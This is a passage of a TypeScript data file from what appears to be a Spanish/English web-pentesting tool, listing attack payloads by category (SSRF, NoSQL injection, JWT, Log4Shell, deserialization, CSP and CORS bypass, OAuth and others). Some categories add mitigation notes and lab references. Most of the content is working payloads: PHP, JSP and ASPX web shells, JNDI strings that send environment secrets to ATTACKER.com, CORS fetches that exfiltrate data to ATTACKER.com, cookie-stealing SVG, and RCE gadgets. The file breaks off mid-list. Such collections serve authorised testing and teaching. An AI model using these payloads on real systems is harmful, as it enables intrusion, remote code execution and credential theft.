    `http://127.0.0.1%2523@ATTACKER.com/`,
    `http://0x7f.0x00.0x00.0x01/`,
    `http://0177.0000.0000.0001/`,
    `http://127.000.000.001/`,
  ],
  mitigation: {
    en: "Validate and allow-list destinations; resolve DNS and block internal/link-local ranges (127.0.0.0/8, 169.254.0.0/16, 10/8, 172.16/12, 192.168/16, ::1); don't follow redirects to internal targets; disable dangerous schemes (file/gopher/dict); segment egress and require IMDSv2. See also the 'Cloud — SSRF to Metadata (IMDS)' category.",
    es: "Valida y aplica allow-list de destinos; resuelve el DNS y bloquea rangos internos/link-local (127.0.0.0/8, 169.254.0.0/16, 10/8, 172.16/12, 192.168/16, ::1); no sigas redirects a destinos internos; desactiva esquemas peligrosos (file/gopher/dict); segmenta egress y exige IMDSv2. Ver también la categoría 'Cloud — SSRF a Metadata (IMDS)'.",
  },
  references: [
    { label: "OWASP — SSRF Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" },
    { label: "PortSwigger — SSRF labs", url: "https://portswigger.net/web-security/ssrf" },
  ],
}

export const openRedirect: PayloadCategory = {
  title: "Open Redirect",
  description: "Payloads para explotar redirecciones abiertas en parámetros redirect/url/return/next",
  tag: "Open Redirect",
  tagColor: "bg-cyan-500/10 text-cyan-400 border-cyan-500/20",
  payloads: [
    `//ATTACKER.com`,
    `///ATTACKER.com`,
    `////ATTACKER.com`,
    `https://ATTACKER.com`,
    `//ATTACKER.com/%2F..`,
    `//ATTACKER.com/%2F%2E%2E`,
    `/\\ATTACKER.com`,
    `//\\ATTACKER.com`,
    `///\\ATTACKER.com`,
    `/%09/ATTACKER.com`,
    `/%0a/ATTACKER.com`,
    `/%0d/ATTACKER.com`,
    `/\t/ATTACKER.com`,
    `//ATTACKER%E3%80%82com`,
    `//ATTACKER%00.com`,
    `https:ATTACKER.com`,
    `https://ATTACKER.com?a=LEGITIMATE.com`,
    `https://LEGITIMATE.com@ATTACKER.com`,
    `https://ATTACKER.com/LEGITIMATE.com`,
    `//ATTACKER.com//LEGITIMATE.com`,
    `javascript:alert(1)`,
    `javascript://comment%0Aalert(1)`,
    `data:text/html,<script>alert(1)</script>`,
    `/%2F%2FATTACKER.com`,
    `/%5C%5CATTACKER.com`,
    `https://ATTACKER.com#.LEGITIMATE.com`,
    `https://ATTACKER.com?.LEGITIMATE.com`,
  ],
}

export const nosqlInjection: PayloadCategory = {
  title: "NoSQL Injection — MongoDB",
  description: "Bypass de autenticación y extracción de datos en MongoDB via operadores $ne, $gt, $where y $regex",
  tag: "NoSQL Injection",
  tagColor: "bg-green-500/10 text-green-400 border-green-500/20",
  payloads: [
    // Auth bypass en JSON body
    '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
    '{"username": {"$ne": null}, "password": {"$ne": null}}',
    '{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}',
    '{"username": "admin", "password": {"$gt": ""}}',
    '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}',
    '{"username": {"$in": ["admin","administrator","root"]}, "password": {"$gt": ""}}',
    // Auth bypass en parámetros URL / form
    "username[$ne]=invalid&password[$ne]=invalid",
    "username[$gt]=&password[$gt]=",
    "username[$regex]=.*&password[$regex]=.*",
    "username=admin&password[$ne]=wrongpass",
    "username[$in][]=admin&password[$gt]=",
    // $where JS injection
    '{"$where": "this.username == this.password"}',
    '{"$where": "sleep(5000)"}',
    '{"$where": "function(){ return true; }"}',
    '{"$where": "1 == 1"}',
    // Extracción ciega (regex enumeration)
    '{"username": "admin", "password": {"$regex": "^a"}}',
    '{"username": "admin", "password": {"$regex": "^ab"}}',
    '{"username": "admin", "password": {"$regex": "^abc"}}',
    // Aggregation injection
    '{"username": {"$lookup": {"from": "users", "localField": "user", "foreignField": "_id", "as": "data"}}}',
    // Array operators
    '{"username": {"$all": ["admin"]}, "password": {"$gt": ""}}',
    '{"username": {"$elemMatch": {"$gt": "a"}}, "password": {"$gt": ""}}',
  ],
}

export const jwtAttacks: PayloadCategory = {
  title: "JWT — Ataques de Token",
  description: "None algorithm, alg confusion RS→HS, kid injection, jku/x5u SSRF, y manipulación de claims",
  tag: "JWT",
  tagColor: "bg-violet-500/10 text-violet-400 border-violet-500/20",
  payloads: [
    // Algoritmo none
    "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6ImFkbWluIiwiaWF0IjoxNTE2MjM5MDIyfQ.",
    // Header con alg: none (decodificado)
    '{"alg":"none","typ":"JWT"}',
    '{"alg":"None","typ":"JWT"}',
    '{"alg":"NONE","typ":"JWT"}',
    '{"alg":"nOnE","typ":"JWT"}',
    // Claims comunes a manipular
    '{"sub":"admin","role":"admin","iat":1516239022,"exp":9999999999}',
    '{"sub":"1","admin":true,"iat":1516239022,"exp":9999999999}',
    '{"userId":"1","isAdmin":true,"exp":9999999999}',
    // kid injection (SQLi en kid header)
    '{"alg":"HS256","typ":"JWT","kid":"../../dev/null"}',
    '{"alg":"HS256","typ":"JWT","kid":"x\' UNION SELECT \'secretkey\'--"}',
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uL2Rldi9udWxsIn0",
    // jku SSRF — servidor externo provee JWKS
    '{"alg":"RS256","typ":"JWT","jku":"https://ATTACKER.com/jwks.json"}',
    '{"alg":"RS256","typ":"JWT","x5u":"https://ATTACKER.com/cert.pem"}',
    // Confusión RS256 → HS256 (firmar con clave pública como HMAC)
    "Técnica: decodificar JWT RS256, cambiar alg a HS256, firmar con la clave pública del servidor como secreto HMAC",
    // Secrets débiles comunes (para hashcat / jwt-cracker)
    "secret",
    "password",
    "123456",
    "qwerty",
    "jwt_secret",
    "your-256-bit-secret",
    "your-secret-key",
    "secretkey",
    "SuperSecret",
    "jwt-secret-key",
    "HS256Key",
    // Claim confusion
    '{"sub":"admin","aud":"https://target.com","exp":9999999999,"iss":"https://trusted-issuer.com"}',
    // Nested JWT / token embedding
    '{"token":"eyJhbGciOiJub25lIn0.eyJhZG1pbiI6dHJ1ZX0."}',
    // jwk header injection — adjuntar la propia clave pública en el header
    '{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"<ATTACKER_MODULUS>","e":"AQAB"}}',
    // Psychic signature (ECDSA) — CVE-2022-21449: firma r=0,s=0 aceptada por implementaciones vulnerables
    "ES256 psychic signature: firma con r=0 y s=0 (bytes nulos) -> válida en libs Java 15-18 sin parche (CVE-2022-21449)",
    // cty / typ confusion y kid path a archivo conocido para HMAC predecible
    '{"alg":"HS256","typ":"JWT","kid":"/proc/self/environ"}',
  ],
  lab: {
    en: "Use PortSwigger's free 'JWT' lab or a local service with a weak key. Reproduce: (1) alg:none, (2) RS256->HS256 confusion using the public key as the HMAC secret, (3) jku/jwk pointing to a JWKS you control on localhost. This tool's JWT Editor helps build the tokens. Use fictitious keys and data.",
    es: "Usa el laboratorio 'JWT' gratuito de PortSwigger o un servicio local con una clave débil. Reproduce: (1) alg:none, (2) confusión RS256->HS256 con la clave pública como secreto HMAC, (3) jku/jwk apuntando a un JWKS que tú controlas en localhost. El JWT Editor de esta herramienta ayuda a construir los tokens. Usa claves y datos ficticios.",
  },
  mitigation: {
    en: "Pin the expected algorithm on the server (don't trust the header 'alg'); reject 'none'; separate keys per algorithm; ignore/allow-list jku/x5u/jwk and kid; validate iss/aud/exp; use long random HS secrets; patch ECDSA libs (CVE-2022-21449).",
    es: "Fija el algoritmo esperado en el servidor (no confíes en el 'alg' del header); rechaza 'none'; separa claves por algoritmo; ignora/allow-list jku/x5u/jwk y kid; valida iss/aud/exp; usa secretos HS largos y aleatorios; parchea libs ECDSA (CVE-2022-21449).",
  },
  references: [
    { label: "OWASP — JWT for Java Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html" },
    { label: "PortSwigger — JWT attacks (labs)", url: "https://portswigger.net/web-security/jwt" },
    { label: "NVD — CVE-2022-21449 (psychic signature)", url: "https://nvd.nist.gov/vuln/detail/CVE-2022-21449" },
  ],
}

export const crlfInjection: PayloadCategory = {
  title: "CRLF Injection / Header Injection",
  description: "Inyección de cabeceras HTTP, cookie splitting, log poisoning y respuestas HTTP divididas",
  tag: "CRLF",
  tagColor: "bg-lime-500/10 text-lime-400 border-lime-500/20",
  payloads: [
    "%0d%0aSet-Cookie: crlf=injection",
    "%0d%0aLocation: https://ATTACKER.com",
    "%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0aContent-Length: 25%0d%0a%0d%0a<script>alert(1)</script>",
    "%0d%0a%0d%0a<script>alert(1)</script>",
    "%0aSet-Cookie: crlf=injection",
    "%0aLocation: https://ATTACKER.com",
    "\\r\\nSet-Cookie: crlf=injection",
    "\\r\\nLocation: https://ATTACKER.com",
    "%E5%98%8D%E5%98%8ASet-Cookie: crlf=injection",
    "%E5%98%8D%E5%98%8A%E5%98%8D%E5%98%8ASet-Cookie: crlf=injection",
    "%u000d%u000aSet-Cookie: crlf=injection",
    "%c0%8dSet-Cookie: crlf=injection",
    // Log poisoning via CRLF
    "%0d%0aX-Forwarded-For: ../../../../etc/passwd",
    "%0d%0aUser-Agent: <script>alert(1)</script>",
    // HTTP response splitting
    "value%0d%0aContent-Type: text/html%0d%0a%0d%0a<h1>Injected</h1>",
    "value%0d%0aX-Custom-Header: injected%0d%0aAnother: header",
    // Cookie injection
    "%0d%0aSet-Cookie: admin=true; Path=/; HttpOnly",
    "%0d%0aSet-Cookie: sessionid=deadbeef; Domain=.target.com",
  ],
}

export const httpSmuggling: PayloadCategory = {
  title: "HTTP Request Smuggling",
  description: "Variantes CL.TE, TE.CL y TE.TE para dessincronizar front-end y back-end. Reemplazar \\r\\n literalmente.",
  tag: "HTTP Smuggling",
  tagColor: "bg-rose-500/10 text-rose-400 border-rose-500/20",
  payloads: [
    // CL.TE — frontend usa Content-Length, backend usa Transfer-Encoding
    `POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED`,
    // TE.CL — frontend usa Transfer-Encoding, backend usa Content-Length
    `POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 3\r\nTransfer-Encoding: chunked\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n`,
    // TE.TE — dos cabeceras Transfer-Encoding, una ofuscada
    `POST / HTTP/1.1\r\nHost: target.com\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: x\r\n\r\n0\r\n\r\nSMUGGLED`,
    // TE ofuscado (bypassea normalización)
    "Transfer-Encoding: xchunked",
    "Transfer-Encoding : chunked",
    "Transfer-Encoding: chunked\\r\\nTransfer-Encoding: x",
    "Transfer-Encoding:\\x0bchunked",
    "Transfer-Encoding:\\x0cchunked",
    "Transfer-Encoding:\\x00chunked",
    "Transfer-Encoding: chunked\\r\\n Transfer-Encoding: chunked",
    // Detección de vuln — prefijo de petición capturada
    `POST / HTTP/1.1\r\nHost: target.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\n0\r\n\r\n`,
    // Capturar request de otro usuario
    `POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 130\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET / HTTP/1.1\r\nHost: target.com\r\nX-Ignore: X`,
  ],
}

export const log4shell: PayloadCategory = {
  title: "Log4Shell / JNDI Injection",
  description: "CVE-2021-44228 y variantes. Sustituir ATTACKER.com por tu servidor LDAP/DNS para confirmar OOB",
  tag: "Log4Shell",
  tagColor: "bg-amber-500/10 text-amber-400 border-amber-500/20",
  payloads: [
    // Básico
    "${jndi:ldap://ATTACKER.com/a}",
    "${jndi:ldaps://ATTACKER.com/a}",
    "${jndi:rmi://ATTACKER.com/a}",
    "${jndi:dns://ATTACKER.com/a}",
    "${jndi:iiop://ATTACKER.com/a}",
    "${jndi:corba://ATTACKER.com/a}",
    "${jndi:nds://ATTACKER.com/a}",
    "${jndi:http://ATTACKER.com/a}",
    // Ofuscados — evasión de WAF
    "${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://ATTACKER.com/a}",
    "${${::-j}ndi:rmi://ATTACKER.com/a}",
    "${jndi:${lower:l}${lower:d}a${lower:p}://ATTACKER.com}",
    "${${upper:j}ndi:${upper:l}dap://ATTACKER.com/a}",
    "${${lower:j}${lower:n}${lower:d}i:${lower:r}m${lower:i}://ATTACKER.com/a}",
    "${${upper:j}${upper:n}${upper:d}${upper:i}:ldap://ATTACKER.com/a}",
    "${j${::-n}di:ldap://ATTACKER.com/a}",
    "${j${lower:n}di:ldap://ATTACKER.com/a}",
    "${j${upper:n}di:ldap://ATTACKER.com/a}",
    "${jndi:ldap://ATTACKER.com/${env:USER}}",
    "${jndi:ldap://ATTACKER.com/${env:HOSTNAME}}",
    "${jndi:ldap://ATTACKER.com/${env:AWS_SECRET_ACCESS_KEY}}",
    "${jndi:ldap://ATTACKER.com/${java:version}}",
    "${jndi:ldap://ATTACKER.com/${sys:java.version}}",
    // En cabeceras comunes afectadas
    "X-Api-Version: ${jndi:ldap://ATTACKER.com/a}",
    "User-Agent: ${jndi:ldap://ATTACKER.com/a}",
    "X-Forwarded-For: ${jndi:ldap://ATTACKER.com/a}",
    "Referer: ${jndi:ldap://ATTACKER.com/a}",
    "Authorization: Bearer ${jndi:ldap://ATTACKER.com/a}",
    "X-Custom-Header: ${jndi:ldap://ATTACKER.com/a}",
    // Log4Shell 2 (CVE-2021-45046) — Context Lookup
    "${jndi:ldap://ATTACKER.com/a}",
    "${ctx:loginId}",
    "${map:type}",
    "${filename}",
    "${web:rootDir}",
  ],
}

export const graphqlAttacks: PayloadCategory = {
  title: "GraphQL — Introspección y Ataques",
  description: "Queries de introspección, batching DoS, inyección en argumentos, bypass de limit y field suggestion",
  tag: "GraphQL",
  tagColor: "bg-sky-500/10 text-sky-400 border-sky-500/20",
  payloads: [
    // Introspección completa
    `{ __schema { queryType { name } mutationType { name } subscriptionType { name } types { ...FullType } directives { name description locations args { ...InputValue } } } } fragment FullType on __Type { kind name description fields(includeDeprecated:true) { name description args { ...InputValue } type { ...TypeRef } isDeprecated deprecationReason } inputFields { ...InputValue } interfaces { ...TypeRef } enumValues(includeDeprecated:true) { name description isDeprecated deprecationReason } possibleTypes { ...TypeRef } } fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue } fragment TypeRef on __Type { kind name ofType { kind name ofType { kind name ofType { kind name } } } }`,
    // Introspección simplificada — enumerar tipos
    "{ __schema { types { name kind } } }",
    // Enumerar queries disponibles
    "{ __schema { queryType { fields { name description } } } }",
    // Enumerar mutations
    "{ __schema { mutationType { fields { name } } } }",
    // Field suggestion bypass (typo intencional para sugerencias)
    "{ users { passwrd } }",
    // Query depth DoS
    "{ a { a { a { a { a { a { a { a { a { a { a { a { a { a { a { a { a { a { a { a { id } } } } } } } } } } } } } } } } } } } } }",
    // Batch query DoS
    '[{"query":"{user(id:1){id}}"},{"query":"{user(id:2){id}}"},{"query":"{user(id:3){id}}"}]',
    // Inyección en argumento string
    '{ user(id: "1 OR 1=1") { id name email } }',
    '{ user(email: "admin@test.com\\\" OR \\\"1\\\"=\\\"1") { id } }',
    // Auth bypass via null
    '{ admin { users { id email password } } }',
    // Aliases para bypass de rate-limit
    "{ a: user(id:1){id} b: user(id:2){id} c: user(id:3){id} d: user(id:4){id} }",
    // CSRF via GET
    "/graphql?query={user(id:1){email}}",
    "/graphiql?query={__schema{types{name}}}",
    "/graphql/console",
    "/v1/graphql",
    "/api/graphql",
    // Fragment circular (DoS)
    "fragment A on User { ...B } fragment B on User { ...A } { user(id:1) { ...A } }",
    // Variables con inyección
    '{"query":"mutation($u:String!,$p:String!){login(username:$u,password:$p){token}}","variables":{"u":"admin","p":"password\\" OR 1=1--"}}',
  ],
}

export const prototypePollution: PayloadCategory = {
  title: "Prototype Pollution",
  description: "Inyección en __proto__, constructor.prototype y Object.prototype para Node.js y apps JavaScript",
  tag: "Prototype Pollution",
  tagColor: "bg-fuchsia-500/10 text-fuchsia-400 border-fuchsia-500/20",
  payloads: [
    // Básico en JSON
    '{"__proto__": {"admin": true}}',
    '{"__proto__": {"isAdmin": true}}',
    '{"__proto__": {"role": "admin"}}',
    '{"__proto__": {"polluted": "yes"}}',
    '{"constructor": {"prototype": {"admin": true}}}',
    '{"constructor": {"prototype": {"isAdmin": true}}}',
    // En URL params
    "__proto__[admin]=true",
    "__proto__[isAdmin]=true",
    "__proto__[role]=admin",
    "constructor[prototype][admin]=true",
    "constructor.prototype.admin=true",
    // Bypass comunes de sanitizers
    '{"__proto__":{"admin":true}}',
    '{"__pRoTo__":{"admin":true}}',
    '{"__PRO__TO__":{"admin":true}}',
    // RCE via prototype pollution en Node.js (dependencias vulnerables)
    '{"__proto__": {"outputFunctionName": "_x; process.mainModule.require(\'child_process\').execSync(\'id\');//"}}',
    '{"__proto__": {"shell": "node", "NODE_OPTIONS": "--inspect=ATTACKER.com:4444"}}',
    '{"__proto__": {"main": "/proc/self/exe", "NODE_OPTIONS": "--require /proc/self/fd/0"}}',
    // lodash merge / deepmerge path
    '{"__proto__":{"toString":{}}}',
    '{"a":{"__proto__":{"admin":true}}}',
    // Contaminación de env
    '{"__proto__":{"env":{"NODE_OPTIONS":"--require /dev/stdin"}}}',
    // AST injection (Handlebars, Pug, etc.)
    '{"__proto__":{"pendingReq":true}}',
    '{"__proto__":{"type":"Program","body":[{"type":"MustacheStatement","path":{"type":"PathExpression","original":"process.mainModule.require(\'child_process\').execSync(\'id\').toString()","parts":[]}}]}}',
  ],
}

export const hostHeaderInjection: PayloadCategory = {
  title: "Host Header Injection",
  description: "Password reset poisoning, cache poisoning y bypass de acceso via cabeceras Host, X-Forwarded-Host, X-Host",
  tag: "Host Header",
  tagColor: "bg-orange-500/10 text-orange-400 border-orange-500/20",
  payloads: [
    // Password reset poisoning
    "Host: ATTACKER.com",
    "Host: target.com:@ATTACKER.com",
    "Host: target.com\\nHost: ATTACKER.com",
    // X-Forwarded headers
    "X-Forwarded-Host: ATTACKER.com",
    "X-Forwarded-Host: target.com, ATTACKER.com",
    "X-Forwarded-For: 127.0.0.1",
    "X-Forwarded-For: 127.0.0.1, 10.0.0.1",
    "X-Original-Host: ATTACKER.com",
    "X-Host: ATTACKER.com",
    "X-Rewrite-URL: /admin",
    "X-Original-URL: /admin",
    "X-Override-URL: /admin",
    "X-Custom-IP-Authorization: 127.0.0.1",
    "X-Forwarded-Server: ATTACKER.com",
    "X-HTTP-Host-Override: ATTACKER.com",
    // Absoluta URL override
    "GET http://ATTACKER.com/ HTTP/1.1",
    // Interno bypass
    "Host: localhost",
    "Host: 127.0.0.1",
    "Host: 0.0.0.0",
    "Host: 192.168.0.1",
    "Host: internal.target.com",
    // Cache poisoning via port
    "Host: target.com:1337",
    // DoubleSub bypass
    "Host: ATTACKER.com.target.com",
    "Host: target.com.ATTACKER.com",
    // Web cache deception
    "X-Forwarded-Host: evil.com/static/../private",
    // Routing-based intrusion
    "Host: target.com\\r\\nX-Injected: header",
  ],
}

export const fileUploadBypass: PayloadCategory = {
  title: "File Upload — Bypass",
  description: "Evasión de filtros de subida: extensiones dobles, null byte, Content-Type spoofing, magic bytes y SVG/PHP shells",
  tag: "File Upload",
  tagColor: "bg-emerald-500/10 text-emerald-400 border-emerald-500/20",
  payloads: [
    // Extensiones PHP alternativas
    "shell.php5",
    "shell.php4",
    "shell.php3",
    "shell.phtml",
    "shell.pHp",
    "shell.PhP",
    "shell.PHP",
    "shell.php.jpg",
    "shell.php.png",
    "shell.php.gif",
    "shell.php%00.jpg",
    "shell.php\x00.jpg",
    "shell.asp;.jpg",
    "shell.aspx;.jpg",
    // Double extension bypass
    "shell.jpg.php",
    "shell.png.php",
    "shell.gif.php",
    ".htaccess con: AddType application/x-httpd-php .jpg",
    // Content-Type spoofing
    "Content-Type: image/jpeg  (con contenido PHP)",
    "Content-Type: image/png   (con contenido PHP)",
    "Content-Type: image/gif   (con contenido PHP)",
    // Magic bytes — prepend a PHP shell
    "GIF89a; <?php system($_GET['cmd']); ?>",
    "\\xff\\xd8\\xff<?php system($_GET['cmd']); ?>",
    "\\x89PNG\\r\\n<?php system($_GET['cmd']); ?>",
    // SVG con XSS / SSRF
    `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>`,
    `<svg><script>alert(document.cookie)</script></svg>`,
    `<svg><image href="http://ATTACKER.com/steal?c="+document.cookie /></svg>`,
    // PHP shells mínimos
    "<?php system($_GET['cmd']); ?>",
    "<?php passthru($_GET['cmd']); ?>",
    "<?php echo shell_exec($_REQUEST['cmd']); ?>",
    "<?php @eval($_POST['x']); ?>",
    `<?php if(isset($_FILES['f'])){move_uploaded_file($_FILES['f']['tmp_name'],'./'.$_FILES['f']['name']);}?>`,
    // JSP shell
    `<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>`,
    // ASPX shell
    `<% Response.Write(new System.Diagnostics.Process(){StartInfo=new System.Diagnostics.ProcessStartInfo("cmd.exe","/c "+Request["cmd"]){RedirectStandardOutput=true}}.Start()?System.IO.Path.GetFullPath("."):string.Empty); %>`,
  ],
}

export const deserialization: PayloadCategory = {
  title: "Deserialization — Java / PHP / Python",
  description: "Gadgets y payloads para deserialización insegura en Java (ysoserial), PHP unserialize y Python pickle",
  tag: "Deserialization",
  tagColor: "bg-rose-500/10 text-rose-400 border-rose-500/20",
  payloads: [
    // Java — detección de tipos serializados
    "Objeto Java serializado: magic bytes AC ED 00 05",
    "Base64 de objeto Java: rO0AB (inicio típico de ObjectOutputStream)",
    // Java — ysoserial gadgets (comandos de referencia)
    "java -jar ysoserial.jar CommonsCollections1 'id' | base64",
    "java -jar ysoserial.jar CommonsCollections3 'id' | base64",
    "java -jar ysoserial.jar CommonsCollections6 'id' | base64",
    "java -jar ysoserial.jar Spring1 'id' | base64",
    "java -jar ysoserial.jar Spring2 'id' | base64",
    "java -jar ysoserial.jar Groovy1 'id' | base64",
    "java -jar ysoserial.jar JRMPClient 'ATTACKER.com:1099' | base64",
    "java -jar ysoserial.jar URLDNS 'http://ATTACKER.com' | base64",
    // PHP — Object injection
    `O:4:"User":2:{s:4:"name";s:5:"admin";s:5:"admin";b:1;}`,
    `a:2:{s:8:"username";s:5:"admin";s:8:"password";s:0:"";}`,
    `O:8:"stdClass":1:{s:5:"admin";b:1;}`,
    // PHP — magic method abuse
    `O:9:"SomeClass":1:{s:4:"file";s:11:"/etc/passwd";}`,
    // PHP — phar:// deserialization trigger
    "phar://./upload/shell.jpg/exploit.php",
    // Python pickle RCE
    "import pickle,os; pickle.dumps(type('exploit',(object,),{'__reduce__':lambda self:(os.system,('id',))})())",
    "Payload pickle base64: cos\nsystem\n(S'id'\ntR.",
    // Python — marshal
    "import marshal,base64; exec(marshal.loads(base64.b64decode('...'))) ",
    // .NET viewstate sin MAC
    "/w...== (viewstate con __VIEWSTATEGENERATOR vacío)",
    "EnableViewStateMac=false → manipular viewstate directamente",
    // Ruby Marshal
    "Marshal.load con gadget GEM",
    // Node.js — serialize-javascript / node-serialize
    `{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}`,
    // Generic detection headers
    "Content-Type: application/x-java-serialized-object",
    "Content-Type: application/x-www-form-urlencoded (con payload serializado en param)",
  ],
}

export const xssCSPBypass: PayloadCategory = {
  title: "XSS — CSP Bypass",
  description: "Bypass de Content Security Policy via JSONP, angular-ng, base-uri, nonce leak y unsafe-eval gadgets",
  tag: "XSS",
  tagColor: "bg-yellow-500/10 text-yellow-400 border-yellow-500/20",
  payloads: [
    // JSONP callback injection (si CDN está en whitelist)
    `<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>`,
    `<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.4.6/angular.js"></script><div ng-app ng-csp><div ng-include="'data:text/html,<script>alert(1)<\\/script>'"></div></div>`,
    // AngularJS sandbox escape (CSP con unsafe-eval bloqueado)
    `{{constructor.constructor('alert(1)')()}}`,
    `{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}`,
    `<div ng-app>{{$on.constructor('alert(1)')()}}</div>`,
    `<script src=//SITE.com/angular.js></script><div ng-app ng-csp id=p>{{$eval.constructor('alert(1)')()}}</div>`,
    // base-uri injection
    `<base href="https://ATTACKER.com/">`,
    `<base href="//ATTACKER.com/">`,
    // script-src nonce — si nonce se repite o predice
    `<script nonce="LEAKED_NONCE">alert(1)</script>`,
    // unsafe-inline bypass via DOM clobbering
    `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">`,
    // Script gadget via trusted whitelisted src
    `<script src="https://www.google.com/jsapi?callback=alert"></script>`,
    `<script src="https://maps.googleapis.com/maps/api/js?callback=alert"></script>`,
    // SVG animateTransform bypass
    `<svg><animateTransform onbegin=alert(1)></svg>`,
    `<svg><animate onbegin=alert(1) attributeName=x dur=1s>`,
    // link preload with CSP bypass
    `<link rel=preload as=script href=//ATTACKER.com/xss.js>`,
    // iframe srcdoc bypass
    `<iframe srcdoc="<script>parent.alert(1)</script>">`,
    // Mutation XSS (mXSS)
    `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,
    `<listing><img src=1 onerror=alert(1)></listing>`,
  ],
}

export const corsAttacks: PayloadCategory = {
  title: "CORS — Misconfiguration",
  description: "Explotación de CORS mal configurado: null origin, subdomain takeover, pre-domain bypass y credenciales",
  tag: "CORS",
  tagColor: "bg-sky-500/10 text-sky-400 border-sky-500/20",
  payloads: [
    // Headers de prueba — enviar con cada request
    "Origin: null",
    "Origin: https://ATTACKER.com",
    "Origin: https://target.com.ATTACKER.com",
    "Origin: https://ATTACKERtarget.com",
    "Origin: https://ATTACKER.target.com",
    "Origin: https://target.com%60.ATTACKER.com",
    "Origin: https://target.com_.ATTACKER.com",
    "Origin: https://target.com!.ATTACKER.com",
    "Origin: https://target.com$.ATTACKER.com",
    // Null origin — desde iframe sandboxed
    `<iframe sandbox="allow-scripts allow-top-navigation allow-forms" src='data:text/html,<script>var req=new XMLHttpRequest();req.open("GET","https://target.com/api/data",true);req.withCredentials=true;req.onload=()=>{fetch("https://ATTACKER.com/?d="+btoa(req.responseText))};req.send()</script>'></iframe>`,
    // CORS con credenciales — PoC completo
    `fetch("https://target.com/api/userinfo",{credentials:"include"}).then(r=>r.text()).then(d=>fetch("https://ATTACKER.com/?d="+btoa(d)))`,
    // Wildcard con credenciales (config inválida pero a veces presente)
    "Access-Control-Allow-Origin: *  +  Access-Control-Allow-Credentials: true",
    // Pre-flight bypass via simple request
    "Content-Type: text/plain (evita pre-flight, permite CORS bypass con simple request)",
    "Content-Type: application/x-www-form-urlencoded",
    // Regex bypass en validación de Origin
    "Origin: https://target.com.evil.com  (si validación es /target\\.com/)",
    "Origin: https://evil-target.com  (si validación es /target.com$/)",
    "Origin: https://target.com@evil.com",
    // Leak via error response
    "Enviar OPTIONS con Origin: null → si responde 200 con ACAO: null → vulnerable",
  ],
}

export const oauthAttacks: PayloadCategory = {
  title: "OAuth / OIDC — Ataques",
  description: "CSRF en state, redirect_uri bypass, code leakage, implicit flow token steal y misconfigurations OIDC",
  tag: "OAuth",
  tagColor: "bg-purple-500/10 text-purple-400 border-purple-500/20",
  payloads: [
    // CSRF en state — omitir o fijar state
    "/oauth/authorize?response_type=code&client_id=CLIENT&redirect_uri=CALLBACK&scope=openid&state=FIXED_STATE",
    "/oauth/authorize?response_type=code&client_id=CLIENT&redirect_uri=CALLBACK&scope=openid  (sin state)",
    // redirect_uri bypass
    "/oauth/authorize?...&redirect_uri=https://ATTACKER.com",
    "/oauth/authorize?...&redirect_uri=https://target.com.ATTACKER.com",
    "/oauth/authorize?...&redirect_uri=https://target.com/callback%2F..%2F..%2FATTACKER.com",
    "/oauth/authorize?...&redirect_uri=https://target.com/callback/../../../ATTACKER.com",
    "/oauth/authorize?...&redirect_uri=https://target.com%40ATTACKER.com",
    "/oauth/authorize?...&redirect_uri=https://ATTACKER.com%23target.com/callback",
    // Implicit flow — token en fragment leakeado a Referer
    "/oauth/authorize?response_type=token&client_id=CLIENT&redirect_uri=CALLBACK",
    // Code leakage via Referer
    "Abrir página externa desde callback → token/code en Referer header",
    // Account linking/chaining
    "Vincular cuenta OAuth con email ya registrado → merge sin verificación",
    // PKCE bypass (code_verifier predecible o no validado)
    "code_challenge=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA&code_challenge_method=plain",
    // Open redirect en post-logout
    "/logout?redirect_uri=https://ATTACKER.com",
    "/logout?post_logout_redirect_uri=https://ATTACKER.com",
    // Token reuse tras revocación
    "Reutilizar authorization code ya canjeado → verificar si acepta segunda vez",
    // OIDC — id_token claim manipulation (alg:none)
    '{"alg":"none"}.{"sub":"victim@target.com","email":"admin@target.com"}.',
    // Misconfigured JWKS endpoint
    "/.well-known/openid-configuration",
    "/.well-known/jwks.json",
    "/oauth/.well-known/openid-configuration",
    // scope escalation
    "/oauth/authorize?...&scope=openid+profile+email+admin",
    "/oauth/authorize?...&scope=openid+read:users+write:users",
  ],
}

export const websocketAttacks: PayloadCategory = {
  title: "WebSocket — Injection & CSWSH",
  description: "Cross-Site WebSocket Hijacking, message injection, CSRF via WS y explotación de mensajes sin autenticación",
  tag: "WebSocket",
  tagColor: "bg-teal-500/10 text-teal-400 border-teal-500/20",
  payloads: [
    // CSWSH PoC — Cross-Site WebSocket Hijacking
